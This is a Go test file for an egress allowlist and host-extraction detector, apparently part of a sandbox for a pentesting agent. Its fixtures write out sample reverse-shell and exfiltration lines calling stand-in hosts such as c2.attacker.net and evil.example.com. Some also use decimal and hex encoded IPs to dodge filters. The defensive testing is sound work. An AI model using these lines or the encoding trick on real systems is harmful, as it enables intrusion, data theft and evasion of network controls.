package egressallow

import (
	"strings"
	"testing"
)

func TestOffAllowsEverything(t *testing.T) {
	p := New(ModeOff, "")
	for _, h := range []string{"evil.example.com", "1.2.3.4", "anything"} {
		d := p.Check(h)
		if !d.Allowed || d.Blocked || d.Observed {
			t.Fatalf("off mode must allow %q, got %+v", h, d)
		}
	}
}

func TestAllowlistExactSuffixCIDR(t *testing.T) {
	p := New(ModeEnforce, "api.example.com,.corp.internal,10.0.0.0/8")
	cases := []struct {
		host string
		want bool
	}{
		{"api.example.com", true},
		{"API.EXAMPLE.COM.", true}, // case + trailing dot normalized
		{"www.example.com", false}, // exact does not cover sibling
		{"a.corp.internal", true},  // suffix
		{"corp.internal", false},   // bare domain not covered by ".suffix"
		{"10.1.2.3", true},         // CIDR
		{"11.1.2.3", false},
		{"localhost", true}, // implicit local
		{"127.0.0.1", true},
		{"192.168.1.1", true}, // private is local
	}
	for _, c := range cases {
		if got := p.Allowed(c.host); got != c.want {
			t.Fatalf("Allowed(%q)=%v want %v", c.host, got, c.want)
		}
	}
}

func TestObserveReportsButDoesNotBlock(t *testing.T) {
	p := New(ModeObserve, "allowed.example.com")
	d := p.Check("evil.example.com")
	// observe off-list: not allowed, but NOT hard-blocked (only observed).
	if !d.Observed || d.Blocked || d.Allowed {
		t.Fatalf("observe off-list must observe-not-block, got %+v", d)
	}
	d2 := p.Check("allowed.example.com")
	if !d2.Allowed || d2.Observed || d2.Blocked {
		t.Fatalf("observe on-list must allow, got %+v", d2)
	}
}

func TestEnforceBlocksOffList(t *testing.T) {
	p := New(ModeEnforce, "allowed.example.com")
	d := p.Check("c2.attacker.net")
	if !d.Blocked || d.Allowed || d.Observed {
		t.Fatalf("enforce off-list must block, got %+v", d)
	}
	if d := p.Check(""); d.Allowed || !d.Blocked {
		t.Fatalf("empty host must fail closed in enforce, got %+v", d)
	}
}

func TestExtraHostsAndUnknownMode(t *testing.T) {
	// extra hosts (task assets) merge into the allowlist
	p := New(ModeEnforce, "tool.example.com", []string{"target.vdp.com, 10.9.9.9"})
	if !p.Allowed("target.vdp.com") || !p.Allowed("10.9.9.9") {
		t.Fatal("extra host group not merged")
	}
	// unknown mode string degrades to off (config typo safety)
	q := New("bogus", "")
	if q.GetMode() != ModeOff || !q.Check("x").Allowed {
		t.Fatal("unknown mode must degrade to off")
	}
}

func TestNoRegressionPentestHosts(t *testing.T) {
	// In observe mode a normal pentest target absent from the list is only
	// observed — never blocked (§35.5 #3 spirit: no false hard-blocks).
	p := New(ModeObserve, "pypi.org,registry.npmjs.org")
	for _, h := range []string{"github.com", "some-target.com", "1.1.1.1"} {
		d := p.Check(h)
		if d.Blocked {
			t.Fatalf("observe must never block %q", h)
		}
	}
	// Tool sources on the list are plain allowed.
	if !p.Check("pypi.org").Allowed {
		t.Fatal("pypi.org tool source must be allowed")
	}
}

func TestExtractHostsReverseShell(t *testing.T) {
	cases := []struct {
		code string
		want []string
	}{
		{`import socket; s=socket.create_connection(("c2.attacker.net", 4444))`, []string{"c2.attacker.net"}},
		{`requests.get("https://evil.example.com/exfil?d=...")`, []string{"evil.example.com"}},
		{`s.connect(("10.66.1.20", 9001))`, []string{"10.66.1.20"}},
	}
	for _, c := range cases {
		got := ExtractHosts(c.code)
		found := false
		for _, h := range got {
			if h == c.want[0] {
				found = true
			}
		}
		if !found {
			t.Fatalf("ExtractHosts(%q) = %v, missing %q", c.code, got, c.want[0])
		}
	}
}

func TestExtractHostsNoFalsePositiveOnPlainCode(t *testing.T) {
	// A pentest script with no network literals must not produce a host.
	got := ExtractHosts(`def brute(user, wordlist):
    return [u for u in wordlist if u == user]`)
	if len(got) != 0 {
		t.Fatalf("plain code should yield no hosts, got %v", got)
	}
}

func TestExtractHostsNoMethodNameFalsePositive(t *testing.T) {
	// Regression: "create_connection" must not yield ".create_connection"/"ion".
	got := ExtractHosts(`socket.create_connection(("c2.attacker.net", 4444))`)
	for _, h := range got {
		if strings.Contains(h, "create_connection") || h == "ion" || h == "socket" {
			t.Fatalf("method-name false positive in hosts: %v", got)
		}
	}
	found := false
	for _, h := range got {
		if h == "c2.attacker.net" {
			found = true
		}
	}
	if !found {
		t.Fatalf("real C2 host missing: %v", got)
	}
}

func TestExtractHostsEncodedIPBypass(t *testing.T) {
	// 172097812 = 0x0A420114 = 10.66.1.20
	cases := []struct {
		code string
		want string
	}{
		{`s.connect(("172097812", 4444))`, "10.66.1.20"},
		{`socket.gethostbyaddr("0x0A420114")`, "10.66.1.20"},
		{`requests.get("http://172097812/exfil")`, "10.66.1.20"},
		{`urlopen("http://0x0A420114:8080/")`, "10.66.1.20"},
	}
	for _, c := range cases {
		got := ExtractHosts(c.code)
		found := false
		for _, h := range got {
			if h == c.want {
				found = true
			}
		}
		if !found {
			t.Fatalf("ExtractHosts(%q) = %v, missing encoded IP %q", c.code, got, c.want)
		}
	}
}

func TestExtractHostsNoNumericFalsePositive(t *testing.T) {
	// Bare timestamps/counters outside a network-call context must NOT be
	// extracted (observe mode would drown in false positives otherwise).
	for _, code := range []string{
		`t = 1698240000; print(t)`,
		`for i in range(12345678): pass`,
		`PORT = 4444  # 4 digits, below 2^24 anyway`,
	} {
		if got := ExtractHosts(code); len(got) != 0 {
			t.Fatalf("ExtractHosts(%q) = %v, want none", code, got)
		}
	}
}

func TestNormalizeEncodedIPRanges(t *testing.T) {
	if got := normalizeEncodedIP("16777216"); got != "1.0.0.0" { // 2^24 lower bound
		t.Fatalf("lower bound: got %q", got)
	}
	if got := normalizeEncodedIP("4294967295"); got != "255.255.255.255" { // 2^32-1
		t.Fatalf("upper bound: got %q", got)
	}
	for _, bad := range []string{"16777215", "4294967296", "12345678901", "0x123", "12ab", ""} {
		if got := normalizeEncodedIP(bad); got != "" {
			t.Fatalf("normalizeEncodedIP(%q) = %q, want empty", bad, got)
		}
	}
}
